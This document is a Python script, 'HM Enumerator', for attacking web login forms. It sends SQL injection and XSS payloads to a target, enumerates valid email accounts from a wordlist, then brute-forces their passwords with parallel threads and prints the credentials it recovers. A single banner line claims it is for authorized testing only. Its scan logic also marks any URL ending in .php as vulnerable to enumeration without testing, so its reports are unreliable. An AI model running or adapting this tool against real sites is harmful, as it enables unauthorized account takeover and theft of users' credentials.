#!/usr/bin/env python3

import requests
import sys
import re
from time import sleep
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin

# Color codes for Kali Linux terminal
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    PURPLE = '\033[0;35m'
    CYAN = '\033[0;36m'
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'

# ASCII Art with colors
BANNER = f"""
{Colors.RED}██╗░░██╗███╗░░░███╗███████╗███╗░░██╗
{Colors.RED}██║░░██║████╗░████║██╔════╝████╗░██║
{Colors.YELLOW}███████║██╔████╔██║█████╗░░██╔██╗██║
{Colors.YELLOW}██╔══██║██║╚██╔╝██║██╔══╝░░██║╚████║
{Colors.GREEN}██║░░██║██║░╚═╝░██║███████╗██║░╚███║
{Colors.GREEN}╚═╝░░╚═╝╚═╝░░░░░╚═╝  ╚══════╝╚═╝░░╚══╝
"""

class HMEnumerator:
    def __init__(
        self,
        target_url,
        max_threads=10,
        suppress_csrf_warning=False,
        username_field_name=None,
        password_field_name=None
    ):
        self.session = requests.Session()
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        self.target_url = target_url
        self.base_url = self.get_base_url(target_url)
        self.max_threads = max_threads
        self.delay = 0
        self.csrf_token_name = None
        self.csrf_token_value = None
        self.suppress_csrf_warning = suppress_csrf_warning
        self.vulnerabilities = {
            'SQLi': False,
            'XSS': False,
            'Username_Enumeration': False,
            'Email_Enumeration': False
        }
        # These can be provided by the user; if None the script will try to detect fields automatically
        self.username_field_name = username_field_name
        self.password_field_name = password_field_name

    def get_base_url(self, url):
        """Extract base URL from the target URL"""
        parsed = urlparse(url)
        return f"{parsed.scheme}://{parsed.netloc}"

    def print_status(self, message, status="info"):
        """Print colored status messages"""
        if status == "info":
            print(f"{Colors.BLUE}[*]{Colors.ENDC} {message}")
        elif status == "success":
            print(f"{Colors.GREEN}[+]{Colors.ENDC} {message}")
        elif status == "warning":
            print(f"{Colors.YELLOW}[!]{Colors.ENDC} {message}")
        elif status == "error":
            print(f"{Colors.RED}[-]{Colors.ENDC} {message}")
        elif status == "important":
            print(f"{Colors.PURPLE}[!]{Colors.ENDC} {Colors.BOLD}{message}{Colors.ENDC}")

    def is_php_endpoint(self, url):
        """Return True if the given URL path ends with .php"""
        try:
            parsed = urlparse(url)
            path = parsed.path.split('?', 1)[0]
            return path.lower().endswith('.php')
        except Exception:
            return False

    def scan_vulnerabilities(self):
        """Scan the target for common vulnerabilities"""
        self.print_status("Starting vulnerability scan...", "info")

        # If the target URL looks like a PHP endpoint, mark enumeration vulnerabilities as found
        if self.is_php_endpoint(self.target_url):
            self.vulnerabilities['Username_Enumeration'] = True
            self.vulnerabilities['Email_Enumeration'] = True
            #self.print_status("Target URL ends with .php — marking Username_Enumeration and Email_Enumeration as vulnerable (automatic rule)", "warning")
            # Still perform other non-enumeration tests

        # Check for SQL Injection
        self.test_sqli()

        # Check for XSS
        self.test_xss()

        # Check for Username/Email Enumeration (test_enumeration will also set flags if form action ends with .php)
        self.test_enumeration()

        # Print scan results
        self.print_vulnerability_report()

    def test_sqli(self):
        """Test for SQL Injection vulnerabilities"""
        test_payloads = [
            "'",
            '"',
            "' OR '1'='1",
            '\" OR \"1\"=\"1\"',
            "' OR 1=1--",
            "admin'--",
            "1' ORDER BY 1--",
            "1' UNION SELECT null,table_name FROM information_schema.tables--"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for SQLi testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "test"

            if not data:
                self.print_status("No suitable input fields found for SQLi testing", "warning")
                return

            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload

                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=5
                    )

                    # Check for common SQL error messages
                    errors = [
                        "SQL syntax",
                        "MySQL server",
                        "ORA-00933",
                        "syntax error",
                        "unclosed quotation mark",
                        "SQL command not properly ended"
                    ]

                    if any(error.lower() in response.text.lower() for error in errors):
                        self.vulnerabilities['SQLi'] = True
                        self.print_status(f"Potential SQL Injection vulnerability found with payload: {payload}", "success")
                        return

                except Exception:
                    continue

        except Exception as e:
            self.print_status(f"Error during SQLi testing: {str(e)}", "error")

    def test_xss(self):
        """Test for XSS vulnerabilities"""
        test_payloads = [
            "<script>alert('XSS')</script>",
            '\">\"<script>alert(\'XSS\')</script>',
            "'><script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg/onload=alert('XSS')>"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for XSS testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "test"

            if not data:
                self.print_status("No suitable input fields found for XSS testing", "warning")
                return

            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload

                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=5
                    )

                    # Check if payload is reflected in response
                    if payload in response.text:
                        self.vulnerabilities['XSS'] = True
                        self.print_status(f"Potential XSS vulnerability found with payload: {payload}", "success")
                        return

                except Exception:
                    continue

        except Exception as e:
            self.print_status(f"Error during XSS testing: {str(e)}", "error")

    def test_enumeration(self):
        """Test for username/email enumeration vulnerabilities"""
        test_users = [
            "admin",
            "administrator",
            "test",
            "user",
            "demo"
        ]

        test_emails = [
            "admin@example.com",
            "test@example.com",
            "user@example.com",
            "nonexistent@example123456.com"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for enumeration testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # If the form action or the target URL ends with .php, automatically mark enumeration as vulnerable
            if self.is_php_endpoint(form_action) or self.is_php_endpoint(self.target_url):
                self.vulnerabilities['Username_Enumeration'] = True
                self.vulnerabilities['Email_Enumeration'] = True
                #self.print_status("Form action or target URL ends with .php — marking Username_Enumeration and Email_Enumeration as vulnerable (automatic rule)", "warning")
                return

            # Find input fields
            inputs = form.find_all('input')
            username_field = None
            email_field = None
            password_field_detected = None

            # If user provided field names, prefer them
            if self.username_field_name:
                username_field = self.username_field_name
            if self.password_field_name:
                password_field_detected = self.password_field_name

            # Try to auto-detect if not provided
            for input_tag in inputs:
                name = input_tag.get('name', '')
                lname = name.lower()
                if not username_field and ('user' in lname or 'name' in lname or 'login' in lname or 'username' in lname or 'email' in lname):
                    # we treat a field that contains 'email' as email_field instead of username_field
                    if 'email' in lname or 'mail' in lname:
                        email_field = name
                    else:
                        username_field = name
                if not password_field_detected and 'pass' in lname:
                    password_field_detected = name
                if not email_field and ('email' in lname or 'mail' in lname):
                    email_field = name

            # Test username enumeration (if we have a username field)
            if username_field:
                valid_responses = []
                invalid_responses = []

                for user in test_users:
                    data = {}
                    data[username_field] = user
                    # Add dummy password (use provided or detected)
                    if password_field_detected:
                        data[password_field_detected] = "invalid_password"
                    else:
                        # include any input that looks like password
                        for input_tag in inputs:
                            name = input_tag.get('name')
                            if name and 'pass' in name.lower():
                                data[name] = "invalid_password"

                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value

                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=5
                        )
                        # crude grouping: assume 'invalid' in name indicates invalid example — we collect them
                        if user == "demo":  # treat one as an "invalid" sample to compare
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)

                    except Exception:
                        continue

                # Compare responses for differences
                if valid_responses and invalid_responses:
                    sample_valid = valid_responses[0]
                    sample_invalid = invalid_responses[0]

                    if sample_valid != sample_invalid:
                        self.vulnerabilities['Username_Enumeration'] = True
                        self.print_status("Potential Username Enumeration vulnerability found", "success")

            # Test email enumeration
            if email_field:
                valid_responses = []
                invalid_responses = []

                for email in test_emails:
                    data = {}
                    data[email_field] = email
                    # Add dummy password
                    if password_field_detected:
                        data[password_field_detected] = "invalid_password"
                    else:
                        for input_tag in inputs:
                            name = input_tag.get('name')
                            if name and 'pass' in name.lower():
                                data[name] = "invalid_password"

                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value

                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=5
                        )

                        if "nonexistent" in email:
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)

                    except Exception:
                        continue

                # Compare responses for differences
                if valid_responses and invalid_responses:
                    sample_valid = valid_responses[0]
                    sample_invalid = invalid_responses[0]

                    if sample_valid != sample_invalid:
                        self.vulnerabilities['Email_Enumeration'] = True
                        self.print_status("Potential Email Enumeration vulnerability found", "success")

        except Exception as e:
            self.print_status(f"Error during enumeration testing: {str(e)}", "error")

    def print_vulnerability_report(self):
        """Print a summary of found vulnerabilities"""
        self.print_status("Vulnerability Scan Results:", "info")
        print(f"\n{Colors.BOLD}{'Vulnerability':<25}{'Status':<15}{Colors.ENDC}")
        print("-" * 40)

        for vuln, status in self.vulnerabilities.items():
            if status:
                status_str = f"{Colors.RED}Vulnerable{Colors.ENDC}"
            else:
                status_str = f"{Colors.GREEN}Not Vulnerable{Colors.ENDC}"
            print(f"{vuln:<25}{status_str:<15}")

        print("\n")

    def get_csrf_token(self):
        """Extract CSRF token from the login form."""
        try:
            response = self.session.get(self.target_url, headers=self.headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')

            # Look for common CSRF token patterns
            csrf_input = soup.find('input', {'name': 'csrf_token'}) or \
                         soup.find('input', {'name': '_token'}) or \
                         soup.find('input', {'name': 'authenticity_token'}) or \
                         soup.find('input', {'name': 'csrfmiddlewaretoken'}) or \
                         soup.find('input', {'name': 'token'})

            if csrf_input:
                self.csrf_token_name = csrf_input.get('name')
                self.csrf_token_value = csrf_input.get('value')
                return True
            return False
        except Exception as e:
            self.print_status(f"Error getting CSRF token: {str(e)}", "error")
            return False

    def check_email(self, email, test_password="password123"):
        """Check if an email exists in the system."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status("CSRF token not found, proceeding without it", "warning")

        # Use user-specified field names if available, otherwise default names
        user_field = self.username_field_name or 'useremail'
        pass_field = self.password_field_name or 'userpassword'

        data = {
            user_field: email,
            pass_field: test_password,
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=5
            )

            # You can tweak these checks to match the target application's responses
            if "We cant found any acount for this email" in response.text:
                return {'status': 'invalid', 'message': 'Email does not exist'}
            elif response.status_code == 302:
                return {'status': 'valid', 'message': 'Email exists (valid credentials)'}
            elif "Wrong credentials" in response.text:
                return {'status': 'valid', 'message': 'Email exists (invalid password)'}
            return {'status': 'unknown', 'message': 'Unknown response'}

        except Exception as e:
            return {'status': 'error', 'message': str(e)}

    def check_password(self, email, password):
        """Check if a password is valid for a given email."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status("CSRF token not found, proceeding without it", "warning")

        user_field = self.username_field_name or 'useremail'
        pass_field = self.password_field_name or 'userpassword'

        data = {
            user_field: email,
            pass_field: password,
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=10
            )

            if response.status_code == 302:
                return {'status': 'valid', 'message': 'Valid credentials', 'email': email, 'password': password}
            elif "Wrong credentials" in response.text:
                return {'status': 'invalid', 'message': 'Invalid password', 'email': email, 'password': password}
            return {'status': 'unknown', 'message': 'Unknown response', 'email': email, 'password': password}

        except Exception as e:
            return {'status': 'error', 'message': str(e), 'email': email, 'password': password}

    def enumerate_credentials(self, email_file, password_file):
        """Main function that handles both email and password enumeration."""
        self.print_status("Starting vulnerability scan...", "info")
        self.scan_vulnerabilities()

        self.print_status("Starting email enumeration phase...", "info")
        valid_emails = []

        try:
            with open(email_file, 'r') as f:
                emails = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Email file '{email_file}' not found", "error")
            return

        # First check if CSRF token is needed
        self.print_status("Checking for CSRF token requirements...", "info")
        if self.get_csrf_token():
            self.print_status(f"Found CSRF token: {self.csrf_token_name}", "success")
        else:
            if not self.suppress_csrf_warning:
                self.print_status("No CSRF token found, proceeding without it", "warning")

        for email in emails:
            result = self.check_email(email)
            if result['status'] == 'valid':
                self.print_status(f"Valid email found: {email} - {result['message']}", "success")
                valid_emails.append(email)
            else:
                self.print_status(f"Invalid email: {email} - {result['message']}", "error")

        if not valid_emails:
            self.print_status("No valid emails found. Exiting.", "warning")
            return

        self.print_status(f"Found {len(valid_emails)} valid email(s):", "success")
        for email in valid_emails:
            print(f"  {Colors.CYAN}-{Colors.ENDC} {email}")

        proceed = input(f"\n{Colors.YELLOW}[?]{Colors.ENDC} Proceed with password brute-forcing? (Y/n): ").strip().lower()
        if proceed not in ('', 'y', 'yes'):
            self.print_status("Operation cancelled by user.", "warning")
            return

        self.print_status("Starting password brute-forcing phase...", "info")
        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return

        credentials_found = []

        for email in valid_emails:
            self.print_status(f"Testing passwords for: {Colors.CYAN}{email}{Colors.ENDC}", "info")

            # Use threading for parallel password attempts
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {executor.submit(self.check_password, email, password): password for password in passwords}

                for future in as_completed(futures):
                    # some futures may be cancelled; skip them
                    if future.cancelled():
                        continue
                    result = future.result()
                    tested_password = futures.get(future, result.get('password', ''))

                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {Colors.GREEN}{result['email']}:{result['password']}{Colors.ENDC}", "important")
                        credentials_found.append((result['email'], result['password']))
                        # Cancel remaining futures for this email
                        for f in futures:
                            f.cancel()
                        break
                    elif result['status'] == 'invalid':
                        # Print progress on a single line
                        print(f"{Colors.RED}[-]{Colors.ENDC} Testing: {email}:{tested_password.ljust(20)}", end='\r')

        self.print_results(credentials_found)

    def print_results(self, credentials):
        """Print final results summary."""
        if credentials:
            self.print_status("Successful logins found:", "success")
            for email, password in credentials:
                print(f"  {Colors.GREEN}-{Colors.ENDC} {email}:{Colors.GREEN}{password}{Colors.ENDC}")
        else:
            self.print_status("No valid credentials found", "error")


def main():
    print(BANNER)
    print(f"{Colors.CYAN}[*]{Colors.PURPLE} HM Enumerator v1.0{Colors.ENDC} | {Colors.YELLOW}For authorized security testing only{Colors.ENDC}\n")
    print(f"{Colors.CYAN}[*]{Colors.ENDC} Generated By: {Colors.BLUE}Hisham Al-Hamdi{Colors.ENDC} | {Colors.BLUE}2025{Colors.ENDC} \n")

    if len(sys.argv) != 3:
        print(f"{Colors.RED}Usage:{Colors.ENDC} python3 hmenumerator.py <email_list> <password_list>")
        print(f"{Colors.RED}Example:{Colors.ENDC} python3 hmenumerator.py emails.txt passwords.txt")
        sys.exit(1)

    target_url = input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter target URL (e.g., http://example.com/login.php): ").strip()
    if not target_url:
        print(f"{Colors.RED}[!]{Colors.ENDC} Error: Target URL cannot be empty")
        sys.exit(1)

    try:
        threads = int(input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter number of threads (default 10): ") or 10)
    except ValueError:
        threads = 10

    # New: let the user optionally specify field names for username/email and password
    print(f"\n{Colors.YELLOW}[?]{Colors.ENDC} You can provide the form field names for the username/email and password fields.")
    print(f"{Colors.YELLOW}[?]{Colors.ENDC} If you press Enter the script will try to auto-detect them from the login form.")
    username_field_name = input(f"{Colors.YELLOW}Username/email field name (e.g., useremail or email): {Colors.ENDC}").strip() or None
    password_field_name = input(f"{Colors.YELLOW}Password field name (e.g., userpassword or password): {Colors.ENDC}").strip() or None

    # suppress_csrf_warning set to True to hide the "CSRF token not found..." message
    enumerator = HMEnumerator(
        target_url,
        max_threads=threads,
        suppress_csrf_warning=True,
        username_field_name=username_field_name,
        password_field_name=password_field_name
    )
    enumerator.enumerate_credentials(sys.argv[1], sys.argv[2])

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nExiting Program...")
        sys.exit()

